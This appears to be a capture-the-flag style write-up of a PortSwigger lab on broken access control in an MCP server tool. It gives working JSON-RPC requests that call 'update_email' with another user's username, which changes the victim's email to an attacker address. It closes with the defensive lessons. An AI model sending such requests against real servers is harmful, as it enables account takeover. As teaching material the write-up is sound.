# Lab: Broken Access Control in an MCP Server Tool

**Category:** MCP (Model Context Protocol) Server Vulnerabilities
**Difficulty:** Apprentice
**Lab link:** https://portswigger.net/web-security/mcp/lab-broken-access-control-in-an-mcp-tool

## Overview

The shop's MCP server authenticates callers via an API key shown on
their account page, sent as a bearer token. One of its tools, however,
takes the **target username as an argument** and trusts it directly,
rather than always acting on the identity the bearer token actually
authenticated. This is a textbook broken access control bug, reached
through an MCP tool instead of a REST endpoint. The goal is to change
`carlos`'s email address while authenticated only as `wiener`.

## Vulnerability Point Identified

- **Transport:** JSON-RPC 2.0 over HTTP POST to `/mcp`, authenticated via
  `Authorization: Bearer <API key>`
- **Tool:** `update_email`
- **Parameter:** the tool's `username` argument

## Analysis

1. Log in with the provided credentials (`wiener:peter`) and copy your
   API key from the account page.

2. Send an `initialize` request to `/mcp`, including your API key as a
   bearer token:
   ```
   POST /mcp HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   Content-Type: application/json
   Authorization: Bearer YOUR_API_KEY

   {"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26","capabilities":{},"clientInfo":{"name":"Burp","version":"1.0.0"}}}
   ```

![alt text](screenshots/2.1.png)

3. List the available tools and locate `update_email`, inspecting its
   input schema to see what arguments it accepts — specifically noting
   that it expects a `username` argument that a normal, single-account
   client would never need to supply (since the API key already
   identifies the caller):
   ```json
   {"jsonrpc":"2.0","id":2,"method":"tools/list"}
   ```
![alt text](screenshots/2.2.png)

4. Call `update_email`, keeping your own `Authorization: Bearer` header,
   but setting the `username` argument to `carlos` instead of your own
   account:
   ```json
   {"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"update_email","arguments":{"username":"carlos","email":"attacker@example.com"}}}
   ```
![alt text](screenshots/2.3.png)

## Result

The lab is solved once `carlos`'s email address has been changed while
authenticated only as `wiener`. PortSwigger marks the lab as **Solved**.

![alt text](screenshots/2.4.png)

## Key Concepts

- **A bearer token proves identity; it doesn't automatically scope every
  argument of every tool call:** Just because a request is correctly
  authenticated doesn't mean every parameter within it is safe to trust —
  the server must still verify that the *target* of an action matches
  the *authenticated caller*, unless the caller has explicit permission
  to act on other accounts.
- **MCP tools often wrap the exact same backend logic as the website's
  own UI:** If the underlying "update email" function has this flaw, it
  will surface through any interface that calls it — the MCP tool simply
  provides another (and often less-scrutinized) way to trigger it.
